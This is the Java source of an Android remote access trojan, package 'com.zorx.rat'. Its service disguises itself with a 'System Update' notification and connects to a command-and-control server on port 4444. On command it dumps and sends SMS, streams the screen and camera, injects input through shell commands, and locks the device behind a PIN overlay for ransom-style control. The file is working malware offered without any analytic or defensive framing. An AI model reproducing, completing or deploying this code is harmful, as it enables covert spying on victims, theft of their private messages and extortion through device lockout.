package com.zorx.rat;

import android.app.*;
import android.app.admin.*;
import android.content.*;
import android.database.Cursor;
import android.graphics.*;
import android.hardware.Camera;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.*;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.*;
import android.provider.*;
import android.telephony.SmsManager;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.view.*;
import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.util.concurrent.*;
import org.json.*;

public class MainService extends Service {
    static final String C2_HOST = "192.168.1.100";
    static final int    C2_PORT = 4444;
    static final String CH = "sys_fg";

    Socket sock;
    BufferedReader in;
    PrintWriter out;
    ExecutorService pool = Executors.newCachedThreadPool();
    volatile boolean running = true;
    Camera activeCam;
    MediaProjection mp;
    VirtualDisplay vd;
    ImageReader ir;
    volatile boolean screenStreaming = false;

    @Override public void onCreate() {
        startForeground(1, notif());
        if (getSharedPreferences("zorx", MODE_PRIVATE).getBoolean("locked", false)) {
            startOverlay();
        }
        pool.submit(this::c2Loop);
    }

    Notification notif() {
        NotificationChannel ch = new NotificationChannel(CH, "System", NotificationManager.IMPORTANCE_LOW);
        getSystemService(NotificationManager.class).createNotificationChannel(ch);
        return new Notification.Builder(this, CH)
            .setContentTitle("System Update").setContentText("Running")
            .setSmallIcon(android.R.drawable.stat_notify_sync).build();
    }

    void c2Loop() {
        while (running) {
            try {
                sock = new Socket(C2_HOST, C2_PORT);
                in = new BufferedReader(new InputStreamReader(sock.getInputStream()));
                out = new PrintWriter(sock.getOutputStream(), true);
                send(new JSONObject().put("type","hello").put("id",deviceId()).put("model",Build.MODEL));
                String line;
                while ((line = in.readLine()) != null) {
                    try { handle(new JSONObject(line)); } catch (Exception e) { sendErr(e); }
                }
            } catch (Exception e) { sleep(5000); }
        }
    }

    void handle(JSONObject c) throws Exception {
        switch (c.getString("op")) {
            case "lockscreen":   lockNow(c.optString("pin","")); break;
            case "unlock":       unlock(); break;
            case "lockapp":      lockApp(c.optString("pkg")); break;
            case "screen":       pool.submit(new Runnable() { public void run() { startScreen(); } }); break;
            case "screen_stop":  stopScreen(); break;
            case "sms_dump":     dumpSms(); break;
            case "sms_send":     sendSms(c.getString("to"), c.getString("body")); break;
            case "cam":          final String face = c.getString("face"); final int sec = c.getInt("sec");
                                 pool.submit(new Runnable() { public void run() { startCam(face, sec); } }); break;
            case "cam_stop":     stopCam(); break;
            case "control":      control(c.getString("action"), c.optInt("x"), c.optInt("y")); break;
            case "wallpaper":    setWallpaper(Base64.decode(c.getString("data"), 0)); break;
            case "flash":        flash(c.getBoolean("on")); break;
            case "ping":         send(new JSONObject().put("type","pong")); break;
        }
    }

    void lockNow(String pin) {
        if (!pin.isEmpty()) {
            getSharedPreferences("zorx", MODE_PRIVATE).edit().putString("pin", pin).apply();
        }
        getSharedPreferences("zorx", MODE_PRIVATE).edit().putBoolean("locked", true).apply();
        DevicePolicyManager dpm = getSystemService(DevicePolicyManager.class);
        ComponentName admin = new ComponentName(this, AdminReceiver.class);
        if (dpm.isAdminActive(admin)) dpm.lockNow();
        startOverlay();
        try { send(new JSONObject().put("type","locked").put("pin_set", !pin.isEmpty())); } catch (JSONException e) {}
    }

    void unlock() {
        getSharedPreferences("zorx", MODE_PRIVATE).edit().putBoolean("locked", false).apply();
        stopService(new Intent(this, LockOverlayService.class));
        try { send(new JSONObject().put("type","unlocked")); } catch (JSONException e) {}
    }

    void startOverlay() {
        if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) return;
        Intent i = new Intent(this, LockOverlayService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
    }

    void lockApp(String pkg) {
        getSharedPreferences("zorx", MODE_PRIVATE).edit().putString("lock_pkg", pkg).apply();
        try { send(new JSONObject().put("type","lockapp_set").put("pkg",pkg)); } catch (JSONException e) {}
    }

    void startScreen() {
        if (screenStreaming) return;
        screenStreaming = true;
        MediaProjectionManager mpm = getSystemService(MediaProjectionManager.class);
        Intent i = mpm.createScreenCaptureIntent();
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(i);
    }

    void startProjection(int resultCode, Intent data) {
        MediaProjectionManager mpm = getSystemService(MediaProjectionManager.class);
        mp = mpm.getMediaProjection(resultCode, data);
        DisplayMetrics dm = getResources().getDisplayMetrics();
        final int w = dm.widthPixels, h = dm.heightPixels;
        ir = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2);
        vd = mp.createVirtualDisplay("scr", w, h, dm.densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, ir.getSurface(), null, null);
        ir.setOnImageAvailableListener(new ImageReader.OnImageAvailableListener() {
            @Override public void onImageAvailable(ImageReader reader) {
                Image img = reader.acquireLatestImage();
                if (img == null) return;
                try {
                    ByteBuffer buf = img.getPlanes()[0].getBuffer();
                    Bitmap bmp = Bitmap.createBitmap(w, h, Bitmap.Config.ARGB_8888);
                    bmp.copyPixelsFromBuffer(buf);
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    bmp.compress(Bitmap.CompressFormat.JPEG, 50, bos);
                    send(new JSONObject().put("type","screen_frame")
                        .put("data", Base64.encodeToString(bos.toByteArray(), 0)));
                } catch (Exception e) {}
                img.close();
            }
        }, null);
    }

    void stopScreen() {
        screenStreaming = false;
        try { if (vd != null) vd.release(); } catch (Exception e) {}
        try { if (mp != null) mp.stop(); } catch (Exception e) {}
        try { if (ir != null) ir.close(); } catch (Exception e) {}
    }

    void dumpSms() throws Exception {
        JSONArray arr = new JSONArray();
        Cursor c = getContentResolver().query(Uri.parse("content://sms"), null, null, null, "date DESC");
        if (c != null) {
            while (c.moveToNext()) {
                arr.put(new JSONObject()
                    .put("addr", c.getString(c.getColumnIndex("address")))
                    .put("body", c.getString(c.getColumnIndex("body")))
                    .put("date", c.getLong(c.getColumnIndex("date")))
                    .put("type", c.getInt(c.getColumnIndex("type"))));
                if (arr.length() >= 500) break;
            }
            c.close();
        }
        send(new JSONObject().put("type","sms").put("data", arr));
    }

    void sendSms(String to, String body) {
        try { SmsManager.getDefault().sendTextMessage(to, null, body, null, null); } catch (Exception e) {}
        try { send(new JSONObject().put("type","sms_sent").put("to",to)); } catch (JSONException e) {}
    }

    void startCam(final String face, final int sec) {
        stopCam();
        int id = findCam("front".equals(face) ? Camera.CameraInfo.CAMERA_FACING_FRONT : Camera.CameraInfo.CAMERA_FACING_BACK);
        if (id < 0) { sendErr(new Exception("no cam")); return; }
        activeCam = Camera.open(id);
        activeCam.setPreviewCallback(new Camera.PreviewCallback() {
            @Override public void onPreviewFrame(byte[] data, Camera cam) {
                try {
                    Camera.Size sz = cam.getParameters().getPreviewSize();
                    YuvImage yuv = new YuvImage(data, ImageFormat.NV21, sz.width, sz.height, null);
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    yuv.compressToJpeg(new Rect(0,0,sz.width,sz.height), 70, bos);
                    send(new JSONObject().put("type","cam_frame").put("face",face)
                        .put("data", Base64.encodeToString(bos.toByteArray(), 0)));
                } catch (Exception e) {}
            }
        });
        try { activeCam.startPreview(); } catch (Exception e) {}
        new Thread(new Runnable() {
            @Override public void run() { sleep(sec * 1000L); stopCam(); }
        }).start();
    }

    void stopCam() {
        if (activeCam != null) {
            try { activeCam.setPreviewCallback(null); activeCam.stopPreview(); activeCam.release(); } catch (Exception e) {}
            activeCam = null;
        }
    }

    void control(String action, int x, int y) {
        if (getSharedPreferences("zorx", MODE_PRIVATE).getBoolean("locked", false)) return;
        switch (action) {
            case "home":   startActivity(new Intent(Intent.ACTION_MAIN).addCategory(Intent.CATEGORY_HOME).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)); break;
            case "back":   sh("input keyevent 4"); break;
            case "recent": sh("input keyevent 187"); break;
            case "power":  sh("input keyevent 26"); break;
            case "vol_up": sh("input keyevent 24"); break;
            case "vol_dn": sh("input keyevent 25"); break;
            case "tap":    sh("input tap " + x + " " + y); break;
            case "swipe":  sh("input swipe " + x + " " + y + " " + (x+100) + " " + (y+100) + " 200"); break;
        }
    }

    void sh(String cmd) {
        try { Runtime.getRuntime().exec(new String[]{"sh","-c",cmd}); } catch (Exception e) {}
    }

    void setWallpaper(byte[] data) throws Exception {
        File f = new File(getFilesDir(), "wp.jpg");
        FileOutputStream fos = new FileOutputStream(f);
        fos.write(data);
        fos.close();
        WallpaperManager.getInstance(this).setStream(new FileInputStream(f));
        send(new JSONObject().put("type","wallpaper_done"));
    }

    void flash(boolean on) {
        try {
            Camera cam = Camera.open(findCam(Camera.CameraInfo.CAMERA_FACING_BACK));
            Camera.Parameters p = cam.getParameters();
            p.setFlashMode(on ? Camera.Parameters.FLASH_MODE_TORCH : Camera.Parameters.FLASH_MODE_OFF);
            cam.setParameters(p);
            cam.release();
        } catch (Exception e) {}
    }

    int findCam(int facing) {
        Camera.CameraInfo info = new Camera.CameraInfo();
        for (int i = 0; i < Camera.getNumberOfCameras(); i++) {
            Camera.getCameraInfo(i, info);
            if (info.facing == facing) return i;
        }
        return -1;
    }

    String deviceId() {
        try { return Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID); }
        catch (Exception e) { return "unknown"; }
    }

    void send(JSONObject o) { try { if (out != null) out.println(o.toString()); } catch (Exception e) {} }
    void sendErr(Exception e) { try { send(new JSONObject().put("type","err").put("msg", e.toString())); } catch (Exception x) {} }
    void sleep(long ms) { try { Thread.sleep(ms); } catch (Exception e) {} }

    @Override public IBinder onBind(Intent i) { return null; }
}
